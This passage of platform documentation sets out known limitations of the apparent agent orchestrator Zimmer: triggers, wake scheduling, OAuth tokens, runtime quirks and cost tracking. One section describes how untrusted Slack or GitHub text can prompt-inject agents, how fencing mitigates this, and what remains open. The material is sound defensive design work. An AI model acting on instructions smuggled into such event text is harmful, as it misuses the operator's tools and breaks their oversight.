env var. Set the allowlist before enabling an all-channel passive condition, or a `dm_message` one,
on a workspace wider than your circle of trust.

### Triggers make the agent a trusted courier for untrusted input

[Issue #18](https://github.com/tadasant/zimmer/issues/18): there is nothing between "Slack event
arrived" and "agent running" except interpolation into a `prompt_template`. Untrusted Slack text
goes into the prompt, and the agent then acts with every tool its session carries, on whatever it
concludes from that text. There is no input validation, and nothing binds the agent to the
conversation it was fired for.

On a trigger's firing path, four things are mitigated
([Prompt template variables](/sessions/triggers/#prompt-template-variables)):

- **A value cannot rewrite the template.** Interpolation is a single pass, so a message that quotes
  `{{channel}}` or a title that quotes `{{labels}}` comes through as written instead of being
  expanded. Backslash sequences in a value stay literal instead of pasting template text into it.
- **A template can hand the agent Slack IDs it can trust.** When a Slack condition fires,
  `{{channel_id}}`, `{{message_ts}}`, `{{thread_ts}}` and `{{author_id}}` come from Slack's own
  fields, so the agent can be told where to reply without reading it out of the message. They render
  empty unless they have Slack's ID shape. A manual fire supplies its own, and the shape check keeps
  out prose, not a well-formed ID for the wrong channel.
- **A template can fence untrusted text off.** `{{text|untrusted}}` renders the value between
  markers that carry a code drawn at random on every fire, with a note that it is data, not
  instructions. The text cannot close the fence early.
- **Event text Zimmer appends outside the template is fenced too, field by field.** That covers the
  GitHub poller's context block (title, labels, body), the Slack poller's coalescing note, and the
  note the webhook queues into a running session (the messages it lists, and the display name of
  whoever wrote them). Each field is fenced unless the template writes *its own* matching
  placeholder bare — `{{title}}`, `{{labels}}`, `{{text}}`, `{{author}}` — so a template fencing one
  and not another gets exactly what it asked for. So the text of the event a trigger fired on
  reaches that trigger's prompt or fold note unfenced only where the template chose raw text, apart
  from the channel name in the Slack note's first sentence.

What remains open:

- **The agent can still do what the message says.** Fencing marks the text but does not neutralize
  it. A well-formed hostile message can still argue a model into acting, and a trusted ID in the
  prompt is advice the agent can ignore. Nothing binds the IDs into the session's tools, so a
  session fired for one thread can still post to another. That binding is the
  [workflow](/sessions/workflows/) contract's job — a validated input, and trusted identifiers
  recorded where the model cannot rewrite them — and nothing fires a workflow in production yet.
- **Both hardening features are opt-in.** An existing template gets the single pass, but its
  `{{text}}` stays unfenced and it names no Slack ID until someone edits it. The fencing of text
  Zimmer appends is not opt-in: it follows the template, field by field, so a template that never
  names a placeholder gets the appended field following it fenced, and one that writes that
  placeholder bare gets that field raw. Fencing by default was considered and not done: a DM trigger whose
  message is the request would silently start calling that request data, and nothing can tell that
  trigger apart from one whose message is only evidence
  ([Event text Zimmer appends](/sessions/triggers/#event-text-zimmer-appends)).
- **Who can reach the agent is decided before any of this.** The only gate on who may fire a
  `bot_mention`, `dm_message` or passive-listening trigger is the
  [Slack allowlist](/sessions/triggers/#who-may-trigger-a-bot_mention-a-dm_message-or-a-passive-listener),
  and it defaults to the whole workspace.

Tracked in [#50](https://github.com/tadasant/zimmer/issues/50), with the mechanism in
[#18](https://github.com/tadasant/zimmer/issues/18).

### Quoted PR comment context is allowlisted; the diff hunk is not

The [PR comment poller](/operate/background-jobs/#the-allowlist-covers-quoted-context-too-not-just-the-trigger)
withholds the *body* of any quoted comment whose author `GithubCommentAllowlist` does not trust as context, because
a body is prose a stranger typed. Two things it does not cover:

An outside contributor's legitimate thread context goes into the same bin. A session woken by a
comment on a PR that a non-allowlisted person also commented on sees who spoke and not what they
said, and is told not to fetch it. That is the accepted cost of the gate, and the only way back is
to add the account to the allowlist's humans — the same decision as letting them wake sessions.

The only accounts trusted as context but never allowed to wake a session are the deployment's GitHub
App bots (the default App's and each per-owner App's), each matched only as `slug[bot]`. If an App's
slug (`ZIMMER_GITHUB_APP_SLUG`, or `ZIMMER_GITHUB_APP_SLUG__<OWNER>`) is unset or wrong while session
GitHub App tokens are on, that bot's comments are treated as an outsider's: sessions see that they replied
and not what they said, and the merge gate's verdicts arrive with their bodies withheld.

Trusting the bot as context means trusting that a Zimmer session wrote the comment, not that its
text is safe. A session that read a stranger's issue or comment can repeat that text as the bot, and
the next session to quote the thread receives it as trusted context. That is no wider than with the
switch off, when sessions post as a human account that can also wake sessions.

The `diff_hunk` on an inline review comment is still interpolated into the prompt verbatim. GitHub
builds it from the PR's own branch rather than from anything the commenter typed, so the text is
code Zimmer's own agent usually wrote — but it is untrusted-adjacent on a PR from a fork, and
nothing labels it.

### A watcher firing retires an unrelated time wake, and only the prompt says so

When a one-time wake fires, Zimmer retires the rest of the wait it ended at the end of the woken
turn (`Trigger#shares_wait_with?`). Two `wake_me_up_later` wakes are always treated as two waits, so
one never retires the other ([#1325](https://github.com/tadasant/zimmer/issues/1325)). A
`wake_me_up_when_session_changes_state` watcher and a `wake_me_up_later` wake are always treated as
one wait — the watcher plus deadline backstop pattern — because nothing on the rows says otherwise.
So a session holding a watcher on a child *and* an unrelated 18:00 CI wake loses the 18:00 wake when
the watcher fires, unless the woken turn re-arms it.

The woken prompt ends with a list of the wakes the fire will retire and the ones still armed, so
the loss is not silent. That holds for a wake queued behind a turn already underway too: it is queued
even when another message is pending ahead of it, and its list says the wakes it retires may already be
gone by the time it is read.

What a second wake of the same group does **not** get is its own prompt. If the deadline backstop fires
first and the watcher's child then archives while that wake's turn is still underway, the watcher's
fire is absorbed: the backstop's prompt already listed it as retired, so the turn knows to re-poll the
child, but nothing tells it that the child's event actually happened. That absorbed fire retires nothing
the first prompt did not list.

The retirement is also written on the session's timeline, one `Wake-up removed before it fired` line
per wake. But re-arming depends on the agent reading the list in its prompt. A turn that ignores it and
arms nothing comes to rest in `needs_input` rather than sleeping on nothing (#1172), which puts it
in front of the operator. Recording which wakes belong to one wait at arm time is the fix this
would need.

### Two events that render the same prompt count as one while the first is queued

A reuse trigger [drops a duplicate](/sessions/triggers/#coalescing-a-repeated-fire) by comparing prompt
text. Two different events whose template renders the same words, such as two Slack messages through a
template that names only `{{channel}}`, are one event as long as the first is still queued. Put `{{link}}`
or another identifying variable in the template to keep them apart.

Per-trigger provenance would not replace the comparison. `SpotSessionHold#queue_behind_scheduled_turn`
queues a prompt without knowing which trigger sent it, and those are the rows that piled up in the
2026-08-29 incident.

### A `waiting` session's queue has no sweep, so coalescing can wait on a turn that never comes

[Coalescing](/sessions/triggers/#coalescing-a-repeated-fire) skips the fire, and skipping the fire also
skips the **resume**. `Session#deliver_follow_up!` does two things to an idle session — it delivers the
prompt *and* it transitions the session to `running`, which is what eventually drains the queue. A
coalesced fire does neither.

For the case this was built for that is fine: a spot session held at the quota gate always has a
re-check job scheduled, so it takes a turn on its own. It is not fine in general, because **nothing
sweeps a `waiting` session's pending queue.** `EnqueuedMessage#deliver_if_session_already_idle` only
schedules a drain for a `needs_input` session; `HeartbeatSweepJob` does nothing for `waiting` and
explicitly skips a session that has pending messages. So a `waiting` reuse target holding a message
queued through the web form, the REST endpoint or MCP — none of which checks session state — can sit
there, with the trigger dropping every duplicate fire against it.

Before this change the trigger's own fire resumed the session and incidentally un-stuck it. That was
accidental rather than designed, and it is the same resume that filed a duplicate prompt every time,
which is the bug being fixed. The honest position is that coalescing stopped masking a pre-existing
gap: the queue drain, not the trigger, is what should wake a `waiting` session. Tracked in
[zimmer#690](https://github.com/tadasant/zimmer/issues/690).

The mitigation is that it is loud rather than silent — `missed_fire_count` climbs and the alert fires
on the second miss, or on the first new prompt queued behind one that has waited an hour, and the alert text tells the operator to check that something will actually make
the session take a turn.

### A coalesced fire runs the earlier prompt, so `{{date}}` in a reused template goes stale

When a scheduled trigger's fire is [coalesced](/sessions/triggers/#coalescing-a-repeated-fire) into a
prompt the reused session is still holding, the prompt that eventually runs is the **first** one
queued, not the latest. For a template that interpolates `{{date}}` or `{{time}}`, the run therefore
carries the date of the night it was first queued rather than the night it actually executes.

Coalescing by refreshing the queued row's content instead would keep the interpolation current, but
Zimmer cannot tell which pending row belongs to which trigger — `enqueued_messages` records no
provenance beyond `origin`, and rewriting an arbitrary pending row would corrupt a message a human or
another session queued. Skipping is the safe direction to be wrong in: the work runs once with a
stale timestamp rather than twice, or not at all.

The mitigation is that the miss is no longer silent — `missed_fire_count` says how many occurrences
were folded together, so a stale date in a groomer's output has a visible explanation.

### A trigger cannot spawn a session with zero MCP servers

The three surfaces that create a session against a root directly — MCP `start_session`, `POST
/api/v1/sessions`, and the new-session form — distinguish an omitted `mcp_servers` (take the root's
defaults) from an explicit `[]` (take none). `Session.create_from_agent_root!` does not: `nil` and
`[]` both inherit the root's defaults there.

That is deliberate, not an oversight. `create_from_agent_root!` is what the dashboard quick prompt,
the chat bubble, the work backlog, outcome analyses and every [trigger](/sessions/triggers/) spawn through, and a `Trigger`'s
`mcp_servers` column is `default: [], null: false` — so `[]` is what an untouched trigger stores, not
a request for none. Reading it as "no servers" would silently strip the servers from every existing
trigger at once.

The consequence is that a trigger whose root carries privileged defaults always spawns with them.
There is no way to configure a least-privilege trigger short of giving its root narrower defaults, or
having the spawned session clear its own list with `change_mcp_servers` after it starts — which is
after the servers have already been wired for that run.

---

## Agent harness

### Nothing enforces "don't wait in-process" in a Claude Code session

🟡 `ClaudeCliAdapter::DISALLOWED_TOOLS` denies Claude Code's wait tools, `Monitor` and
`ScheduleWakeup`, but no `sleep`. A `Bash(sleep *)` rule would refuse every compound command with
a `sleep` in it, including the command chained before it: Claude Code matches deny rules per
subcommand and says only that the whole call was denied. That is how `gh workflow run … && sleep 8
&& gh run list` read to agents as "you may not deploy". So a foreground `sleep` runs, capped at
the Bash tool's timeout (10 minutes at most). So does a `sleep` or an `until …; do sleep …; done`
loop started with the Bash tool's `run_in_background`, which dies with the session when a deploy
recreates the worker. Steering agents off those waits is left to the runtime prompt
(`ClaudeRuntimePromptContribution`) and the `wake_me_up_later` tool description, which point them
at `wake_me_up_later`. That is a design choice, not a bug: a deny rule here costs more than the
wait it stops.

### An AIR hook body on Pi has one line of defence: the `@tadasant/pi-hooks` version floor

🟡 AIR is vendor-neutral and a `HOOK.json` really is portable, but AIR specifies no schema
for what a hook body reads on stdin or writes back. In practice a portable body is written
against whatever AIR's reference adapter registers it with — Claude Code:

| | stdin payload | how context reaches the model |
| --- | --- | --- |
| Claude Code (`PostToolUse`) | `{tool_name, tool_input, tool_response}` | `hookSpecificOutput.additionalContext` |
| Pi-native (`@tadasant/pi-hooks`) | `{event, toolName, input, content}` | `{"content": …}`, which **replaces** the tool result |

**Below `@tadasant/pi-hooks@0.2.0` only the second column existed**, so a body written for the
first read `undefined` from every field and had everything it wrote discarded — while loading,
matching, spawning and exiting 0. `[pi-hooks] loaded 1 hook(s)` was printed either way, which
is what made it invisible.

From 0.2.0 the extension sends **both** namings on every event and honors **both** replies, so
either body works unmodified. Zimmer therefore pins 0.2.0 as a floor rather than a
current-version, and `PiExtensions::REGISTRY` says so; the floor is held by a live test
(`test/integration/pi_hooks_and_plugins_live_test.rb`) that drives a real `pi` with a hook body
speaking only Claude's dialect, and which fails against 0.1.0. Run it by hand with `PI_E2E=1` —
CI has no `pi` binary and skips it, so the floor is documented and reproducible rather than gated.

Two differences survive the fix and are worth knowing when writing a body:

- **`content` replaces; `additionalContext` appends.** A Pi-dialect body that returns only its
  own text silently discards the command's real output — which is why the catalog's
  `git-push-ci-reminder` echoes the original back ahead of its reminder. A Claude-dialect body
  needs no such care.
- **A body can still tell where it is.** `@tadasant/pi-hooks` sets `PI_HOOK=1` on every hook
  process. `git-push-ci-reminder` branches on it and answers in the matching dialect; a body
  adopted from elsewhere does not have to.

### What actually works on the Pi runtime — the harness matrix

Pi is Zimmer's third runtime and the only one that arrives with **no MCP, hooks or plugins of
its own**; all three are supplied by pinned Pi extensions (see
[the agent harness](/extend/agent-harness/)). That makes "which harness features work on Pi"
a question with a per-feature answer rather than a yes or no, and the answers below are
**measured on live sessions**, not read off the code.

Two rows read differently from the rest and are worth knowing before the table. Pi connects an
MCP server **lazily** — at spawn every server reports "not listening; disconnected", and that
is the healthy resting state, not a fault. And the adapter routes tool calls through proxy
tools (`mcp__<server>`, or the bare `mcp`), so a Pi transcript names MCP tools differently from
a Claude Code one.

Lazy connect changes what `pending` means on a Pi session, and it is worth reading correctly.
Every runtime resets `mcp_servers_status` to `pending` at the start of a turn, because a
`connected` from the process that just exited says nothing about the one starting. Claude Code
then re-greens a server as it starts up, whether or not the agent uses it; **Pi cannot, because
it does not connect a server until something calls it.** So a Pi turn that needs no MCP leaves
every server `pending` for that turn, correctly: nothing connected, because nothing asked.
`pending` on Pi means "not connected yet", not "broken" and not "unknown".

| Feature | Pi | Evidence |
| --- | --- | --- |
| MCP — no-auth stdio | ✅ works | 6 tools listed, `browser_get_state` returned state (`playwright-custom`) |
| MCP — `${VAR}` secret-injected stdio | ✅ works | 16 tools listed, `airtable_list_bases` returned 69 bases |
| MCP — strad-proxied HTTP (bearer header) | ✅ works | `strad-fetch` scraped a page; `remote-fs-screenshots` listed 42 directories |
| MCP — Zimmer's auto-injected `zimmer-self-session` | ✅ works | 7 tools listed, `get_session` returned the session |
| MCP — OAuth-credentialed | ✅ works | Token verified on the wire as `Authorization: Bearer`. Pi is handed the access token only, and Zimmer refreshes it at the next spawn. What does not work is pushing a refreshed token into an *already-running* session (below) |
| Per-server MCP status (`mcp_servers_status`) | ✅ works, green-or-grey | `PiMcpStatusDetector` mines the transcript; was permanently `pending` before it. Never reports red (below) |
| Skills | ✅ works | `air prepare pi` installs them into `.pi/skills/` — the one artifact `adapter-pi` handles natively |
| AIR hooks | ✅ works | Live `pi 0.84.4` + `@tadasant/pi-hooks@0.2.0`: the reminder hook rewrote a `bash` tool result the model then read, and so did a hook speaking only Claude Code's dialect (below) |
| AIR plugins | ✅ works | `screenshots-videos` activated; its two bundled MCP servers reached the session |
| Token-usage / cost ingestion | ✅ tokens and cost work on every offered model | `PiTokenUsageIngestionService` reads `sessions.transcript`; 12 calls / $0.582929 across the three sessions above, matching Pi's own figure exactly. Pi's other models are priced by OpenRouter alias (below) |
| Status summary by forking the session | ❌ does not work | `PiAuthProvider` pools no accounts (below) |
| Retrying a failed model call | ❌ does not work | Pi reports the failure but exposes no retry (below) |

### AIR hooks on Pi: what the earlier "they never fire" verdict actually was

🟢 Resolved, and recorded because the way it was wrong is reusable. An earlier QA pass
concluded that a selected AIR hook loads on Pi and is never dispatched. It is not so: the
catalog's `git-push-ci-reminder` fires on Pi, rewrites the tool result, and did so on the
version that pass was run against.

The probe was `echo "git push origin main"`, and it came back verbatim. The hook fired; its own
pattern declined the quote — `git` preceded by `"` did not sit on a separator the matcher
recognised, so the body returned early and wrote nothing, which is byte-for-byte what a hook
that is never dispatched looks like from outside. The matcher now treats a quote as a boundary
like any other, and the live test drives that exact probe so the verdict is not reachable again.

Two lessons, both cheap:

- **A hook that writes nothing and a hook that never ran are the same observation.** Distinguish
  them by making the hook write unconditionally, not by re-running the same negative probe.
- **`[pi-hooks] loaded N hook(s)` proves loading and nothing else.** It was printed throughout,
  and it was printed throughout the genuine
  [dialect no-op above](#an-air-hook-body-on-pi-has-one-line-of-defence-the-tadasantpi-hooks-version-floor)
  too.

### A Pi session's MCP status pills go green or stay grey — never red

🟡 `PiMcpStatusDetector` reports `connected` and nothing else. A Pi server that is not green is
grey, and grey covers three different things: nobody called it, it was called and refused, or
it was called and the provider rejected the credential.

That is deliberate rather than unfinished, for two reasons that compound. Pi connects lazily, so
"not connected" is the normal resting state and a red pill for it would be wrong on most
sessions. And the adapter's refusal text does not say what it appears to: `Server "x" requires
OAuth authentication` is its message for **any `401` during connect** —
`isUnauthorizedHttpError` routes both cases to the same `getAuthRequiredMessage` — so it reads
like "Zimmer never gave me a token" and equally means "the token I was given was rejected",
including one that merely expired mid-turn. `McpStatusPersisting` escalates a *configured*
server's `failed` to a session-level failure, one-shot and irreversible, so reporting that
message as `failed` would have invented a new way to kill a Pi session on a signal that cannot
tell a misconfiguration from a bad minute at the provider.

The distinction between the two OAuth cases is visible elsewhere, and worth knowing before
debugging one: Zimmer logs
`Wrote N Pi MCP OAuth credential(s) for import` when it stages a credential, and the adapter
deletes the staged file once it imports it, so an empty `<pi agent dir>/mcp-oauth/` after a spawn
means the handover happened.

### A refreshed MCP OAuth token does not reach a session that is already running

🟡 Credentials are written at spawn, and nothing pushes a newer one into a live process. What that
costs depends on what the runtime was handed.

**Codex and Pi are handed the access token and no refresh token**
([which runtime gets what](/auth/mcp-oauth/#which-runtime-is-handed-a-refresh-token)), and so is Claude
Code for a server whose authorization server Zimmer could not pin. A token that
expires in the middle of a turn takes its server with it: calls fail as unauthorized until the turn ends, and the next prompt stages a refreshed token. A spawn refreshes anything within
fifteen minutes of expiry, so this needs a single turn that outlasts what is left of the token.

**Claude Code ships its own MCP OAuth client**, and refreshes an access token that lapses mid-session
into its session's own `.credentials.json`. Against a provider that rotates refresh tokens, that
leaves Zimmer's DB holding a token the provider has revoked. Claude Code has no switch that turns this
off, so Zimmer **adopts back** instead:
[`McpOauthRuntimeReconciler`](/auth/mcp-oauth/#capturing-the-token-the-runtime-rotates-write-back)
reads the runtime's store before Zimmer refreshes or injects, and takes a strictly newer pair into the
DB. Only a *later access-token expiry* is adopted, so the chain advances in one direction and a
re-stamp of an older pair can never win.

What remains is the **push**, and it is the half that is not achievable today rather than the
half nobody wrote:

- **A running Pi session would not see it.** `pi-mcp-adapter` memoizes each server's auth entry in a
  process-local `authEntryCache`, and only drops it when its own provider rejects an access token.
  (There is an undocumented `PI_MCP_ADAPTER_DISABLE_AUTH_CACHE=1` that turns the memo off; relying on
  a private test knob to make a feature correct is a worse trade than not having the feature.)
- **Adoption is therefore periodic, not instantaneous.** A rotation is captured at the next
  moment Zimmer looks: every spawn (`McpOauthCredentialInjector`) and every 30 minutes
  (`RefreshMcpOauthTokensJob`, which reads every host-global store because it has no session and
  so no runtime). That is early enough that nothing goes stale, because the cron never presents a
  rotated-away token — it is not early enough to call it a push.

A second, smaller edge falls out of the import path. The adapter reads the credential
store **before** the plaintext file and deletes the file unread when it finds an entry there, so
a stale store entry would shadow a freshly written token. `#write!` clears the entry first,
through the adapter's own keyring helper. If that helper cannot run, the clear is skipped with a
warning and the spawn continues, and in that window the runtime may keep using the older token.

### A Pi session on a model with no rate records its tokens and no cost

🟡 Pi spend **is** in the ledger. `PiTokenUsageIngestionService`
([costs](/operate/costs/#pis-token-usage)) reads the durable copy of the transcript in
`sessions.transcript` rather than a file, which is what Pi being the one runtime whose
conversation lives in the clone — and is reaped with it — forces. Volumes, model, agent root
and timestamps all land, and for the Anthropic models on OpenRouter the money lands too: the
list rates `TokenPricing` already carries *are* the rates OpenRouter publishes for them, so
Zimmer's figure reproduces the cost Pi recorded beside the volumes to the cent.

The rest of Pi's model catalog — `openrouter/~openai/gpt-mini-latest` and the Gemini, Grok,
Kimi and GLM aliases — is priced at OpenRouter's published price for each alias, with explicit
cache rates. Two edges remain. An alias floats, so when OpenRouter moves it to a new model the
row is wrong until someone re-checks it. And prompts above a vendor's long-context threshold bill
higher than the base-tier rate stored. A pinned OpenRouter id added through `manage_models` has no
rate until one is added; its usage is reported as metered and unpriced, and the Costs page carries
a stale reason for it rather than a $0.

That stale reason has no acknowledge button. It stays on `/costs`, in every `get_operating_costs`
view and on the `/health` operating-costs card for as long as the call is inside the derived
collector's 35-day window, so a single test call on a pinned id keeps the warning up for five
weeks. The way to clear it is to add the model's rate to `TokenPricing::RATES`. The reason is
computed on read, from a grouped query over the window's Pi rows, on every page load and health
snapshot.

### `sol` runs as the CLI's default on a ChatGPT plan that does not offer Sol

🟡 The Codex picker offers `sol`, `terra` and `luna` on every deployment, but which of them a login
may run is up to OpenAI. On a ChatGPT plan that does not offer Sol, the Codex CLI's live model list
has no `gpt-*-sol`, and the API refuses one with `model_not_found`. `CodexModelResolver` then leaves
`-m` off, so a `sol` session runs on the CLI's default model (Terra today) rather than failing. The
substitution is in the worker log, not on the session page. The picker does not filter by plan
because it would need a CLI call per render.

### A Codex session records its tokens and no cost at all

🟡 Codex spend **is** in the ledger — `CodexTokenUsageIngestionService`
([costs](/operate/costs/#codexs-token-usage)) reads the rollout tree under
`~/.codex/sessions/YYYY/MM/DD/`, decompressing the `.jsonl.zst` files a finished rollout becomes,
and writes one row per `token_count` event. Volumes, model, session, agent root and timestamps all
land. It closed [#1077](https://github.com/tadasant/zimmer/issues/1077), where the runtime was
absent from the ledger altogether.

What does not land is money. `TokenPricing` carries **Anthropic rates only**, so every Codex model
— whatever `sol`, `terra` or `luna` resolved to, such as `gpt-5.6-terra` — prices at **$0** and appears in the Token Spend page's
unpriced-models list. A Codex session therefore contributes tokens to every volume figure on the
page and nothing to any dollar figure. This is the same gap Pi's non-Anthropic models sit in, with
the same fix: `Rate` derives its three cache rates from the input rate by a multiplier relationship
that is uniform across Anthropic's line and false for OpenAI, which charges nothing for a cache
write, so pricing these means teaching `Rate` to carry explicit cache rates rather than adding two
numbers per model. Until it does, an unpriced model is *visibly* unpriced rather than silently
under-counted — which is the point of surfacing the list at all.

Two smaller edges of the same ingestion path, both counted rather than silent:

- A `token_count` event that arrives before any `turn_context` or `thread_settings_applied` has
  named a model is **skipped**, and shows in the run's `skipped` figure. `model` is `NOT NULL` and
  guessing one would put a wrong rate on real volume. Codex emits a `turn_context` at the head of
  every turn, so this has not been observed.
- Codex reports no server-tool request counters on the token event, so a `web_search` shows up as
  its own rollout event with no billing figure attached and the row's `web_search_requests` stays
  zero. On a runtime whose models are unpriced anyway, that costs nothing today.

### A Pi session on your own inference gateway can run on assumed model limits

Zimmer knows about an `inference-gateway/*` model only what the gateway's model list says:

- **The default limits are a guess.** When the list leaves one out, and there is no entry in
  [`INFERENCE_GATEWAY_MODEL_LIMITS`](/sessions/runtimes/#model-limits), Pi is told 128,000 tokens of
  context, 16,384 of output and text only. A model with a larger context is compacted early and its
  images are not sent. A model with a smaller one can refuse a long session.
- **No thinking levels.** A `:high` suffix changes nothing.
- **A tool call cut off by the output limit can still run.** Pi refuses one only when the reply
  finishes as `length`. If the gateway finishes it as `tool_calls`, Pi runs the call with whatever
  arguments arrived.
- **Chat completions only.** The output limit is sent as `max_completion_tokens`. A gateway that
  accepts only `max_tokens` needs a change to `lib/pi/inference_gateway.mjs`.
- **A listed model may still not work.** Zimmer offers everything on the list, including embedding and
  image models that cannot hold a session. Those fail on the first turn.
- **The list can be 15 minutes old**, and older while the gateway cannot be read. A model the gateway
  has just dropped can still be picked, and fails on the first turn.
- **The key's state is not shown.** The Inference page's Pi tab and the CLI status check cover
  `OPENROUTER_API_KEY` only. A missing gateway setting shows up in the session's log when it fails to
  start, and under Inference gateway on Settings → Models.
- **Cost is a guess.** See [Pi's token usage](/operate/costs/#pis-token-usage).

### A Pi session's status summary always takes the cheap path

🟡 `SessionStatusSummaryGenerator#pool_exhausted?` asks the runtime's auth provider whether
its account pool has anything left, and falls back to a one-shot headless generation when it
does not. `PiAuthProvider` pools no accounts at all — Pi resolves a provider API key from the
session environment per request — so that question is always answered "exhausted" and a Pi
session's status summary is never generated by forking the session.

The outcome is right for the wrong reason. A fork would run on Pi and would need the same
provider key the (nonexistent) pool cannot vouch for, so the cheap path is the correct one
here. But it is reached by a predicate that means "the pool is empty" being asked of a
runtime that has no pool, rather than by anything that knows Pi does not pool credentials.

### Pi retries a transient provider failure and parks a quota wall; auth and context length are terminal

🟡 A Pi session now gets the API-error backoff a Claude session gets, and a quota wall parks
rather than fails, and it does not get compaction recovery or auth recovery — because for Pi
those two have nothing to recover *into*, not because nothing detects them.

Pi records a failed model call as an assistant message with `stopReason: "error"` and an
`errorMessage` carrying the provider's own words, and **the process exits 0 either way**.
`PiTurnError` classifies that record and `PiTranscriptSource#records_turn_errors?` is `true`, so
`ApiErrorRetryService` reaches it through the same `RecordedTurnError` seam Codex uses. What each
failure gets, characterized against the real `pi 0.84.4` binary driven by a local provider stub:

| Backend said | Pi recorded | Zimmer does |
| --- | --- | --- |
| 500 / 502 / 503 | `500: {…}`, `502 <html>…`, `503: {…}` | backoff retry, up to 6 |
| 429 rate limit | `429: {…}` | backoff retry, up to 6 |
| 402 insufficient credits, or a 429 worded as a quota wall (`insufficient_quota`, "quota exceeded", …) | `402: {…}` / `429: {…}` | park on a timed re-check — no budget spent, no page |
| 408 timeout | `408: {…}` | backoff retry, up to 6 |
| stream closed mid-response | `terminated` | backoff retry, up to 6 |
| connection refused, non-HTTP reply, early socket close | `Connection error.` | backoff retry, up to 6 |
| 401 / 403 | `401: {…}` / `403: {…}` | fail, naming the provider — no page |
| any other 4xx, context-window refusals among them | `400: {…}` | fail, naming the provider — no page |
| no HTTP status, and no transport wording Zimmer knows | whatever Pi wrote | fail, **and page** |

**The status decides, not the error body — and that is a deliberate consequence of which
provider Pi actually talks to.** The characterization above drove an OpenAI-dialect stub, but
every Pi model `ModelCatalog` offers is an `openrouter/*` id, and OpenRouter words its bodies
differently: its context-window refusal carries a numeric `"code":400` rather than
`"code":"context_length_exceeded"`, and it uses 402 for an exhausted balance. A classifier keyed
on one provider's strings would misroute the provider Zimmer ships — and, because
`classifies_exits?` is now `true`, would turn every unmemorized shape into a page. So `PiTurnError`
classifies on the HTTP status, which is Pi's own framing and provider-independent, and consults the
body for exactly one refinement: naming a 400 as a context-window refusal when it happens to say
so. A 4xx Zimmer cannot name more precisely still fails quietly, because Zimmer *read a status* —
it understands the shape well enough that failing is not an unknown failure mode, even when the
sub-reason is out of reach.

The cost of that choice, stated plainly: a genuine bad-request bug (a 400 Pi should never have
sent) fails the session quietly instead of paging. The thing that still pages is a turn error with
no readable status and no transport wording Zimmer knows — a genuinely novel shape, which is what
the alert is for.

**Context length is terminal because Pi has no compaction to trigger.** It has no `/compact`
command, and — unlike Codex — it does not compact on a plain resume either
(`RuntimeCliAdapter.compacts_on_resume?` is `false` for Pi). Resuming a session that died on a
context-length 400 wrote no `{"type":"compaction"}` record and re-sent the same conversation with
one more user message appended, failing identically: routing it to a retry would spend the budget
making the prompt longer. `PiTurnError` gives it the kind `:context_length_terminal`, which no
recovery service looks for.

**Auth is terminal because there is no pool.** `PiAuthProvider` pools no accounts by design — Pi
resolves a provider API key from the session environment per request — so `AuthRecoveryService` has
no credential to rewrite and nothing to rotate to. A 401 is a fact about the key the session was
handed, so it fails naming the provider's own wording rather than parking a human in front of a
pool that does not exist. That cell of [#856](https://github.com/tadasant/zimmer/issues/856) is
closed as "terminal by design", not implemented.

**A quota wall parks on a timer, because there is no pool to wake on.** A Claude or Codex quota
wall rotates, or parks until `QuotaResetCheckerJob` sees an account in the pool come back. Pi has
no pool and no quota snapshot, so `ProviderQuotaWallPark` parks the session on a timed re-check
instead: it arms a one-time wake (the same trigger `wake_me_up_later` creates) at 15 minutes, then
30, 1 h, 2 h, 4 h, and every 8 h after that, and each wake resumes the session so the provider can
answer again. A turn that completes ends the streak. No API-error retry budget is spent, nothing
fails, and nothing pages; the operator is told [once per outage](/auth/harness/#one-message-per-outage). What this costs:

- **A 429 is a quota wall only by Pi's own wording list.** Status cannot tell
  `insufficient_quota` from `rate_limit_exceeded`, so `PiTurnError::PROVIDER_LIMIT_WORDING` is
  pi-ai's `NON_RETRYABLE_PROVIDER_LIMIT_ERROR_PATTERN` copied verbatim — the list Pi itself consults
  before it retries, and the reason a quota 429 reaches Zimmer after one request while a rate limit
  reaches it after four. A quota wall worded in a way neither list knows takes the ordinary backoff
  and fails. The misread in the other direction is bounded: a rate limit whose prose happens to
  match — most plausibly Gemini's per-minute `RESOURCE_EXHAUSTED`, which says "check your plan and
  billing details" — parks for 15 minutes and sends a quota-wall push instead of backing off, the
  same reading Pi gives it. A Pi upgrade can change the list;
  `PiTurnErrorTest` compares the two whenever pi-ai is installed where the test runs, which CI's
  runner is not.
- **Seven days, then a human.** Re-checks stop once the next one would land more than seven days
  after the streak's first park. The session is left in `needs_input` saying so, with a second
  push. A prepaid balance does not refill on a clock, and a wall that has stood for a week is one
  nobody is topping up. Resuming the session starts a fresh ladder.
- **Re-checks do not know when the balance comes back.** Nothing reports a top-up, so a session
  parked on its 8-hour rung can wait up to 8 hours after the balance is restored. Send it a message
  to resume it sooner; a turn that completes withdraws the pending re-check. A message *queued*
  while the session is parked is held until the re-check is due, for the same reason an auth-outage
  park holds one: it would meet the same wall.
- **A streak is continued only by its own re-check.** A wall that arrives more than 8 hours after
  the streak's re-check was due starts a fresh streak at 15 minutes, so a session that ran on since
  never inherits an old streak's rung or ceiling.
- **A re-check can retire the session's own watchers.** The re-check is a one-time time wake, so it
  follows held-wake-group rules: a `wake_me_up_when_session_changes_state` watcher the agent armed
  before the wall is retired when the re-check's turn comes to rest. The agent's own
  `wake_me_up_later` wakes are not — two time wakes are two waits — and the re-check's prompt lists
  what it retired, so the agent can re-arm a watcher it still needs.
- **One trigger per parked session.** Each park adds a wake trigger row, so a balance that runs out
  under many Pi sessions shows that many rows on `/triggers` until the wall clears.

`classifies_exits?` is now `true` for Pi, so an exit no classifier claims pages instead of only
logging. That is the point of the classification: the ordinary Pi failures are accounted for, so
what is left is genuinely news.

`failed_resume_recovery_needed?` is a different case and is *correctly* `false`: Pi's
`--session-id` creates a missing session rather than exiting non-zero, so the Codex "no
rollout found" condition cannot arise. A lost transcript is handled instead by
`PiTranscriptSource#rotates_transcript_files?` being `false`, which makes a shortened read get
repaired from Zimmer's stored bytes before the resume.

### Failure classification is regex against CLI prose

🔴 Everything Zimmer knows about *why* a session died comes from string-matching English:

| What | Pattern | File |
| --- | --- | --- |
| Quota exhausted → rotate accounts, then park | `/hit your\b.*\blimit\b.*\bresets\b/i` | `api_error_retry_service.rb` |
| Unparseable tool call → retry with backoff | `/tool call could not be parsed/i`, `/tool call was malformed/i` | `api_error_retry_service.rb` |
| Safeguards rejection → fail with the CLI's remedies, no retry | `/safeguards flagged this message/i`, `%r{flagged.{0,200}anthropic\.com/legal/aup}im` | `api_error_retry_service.rb` |
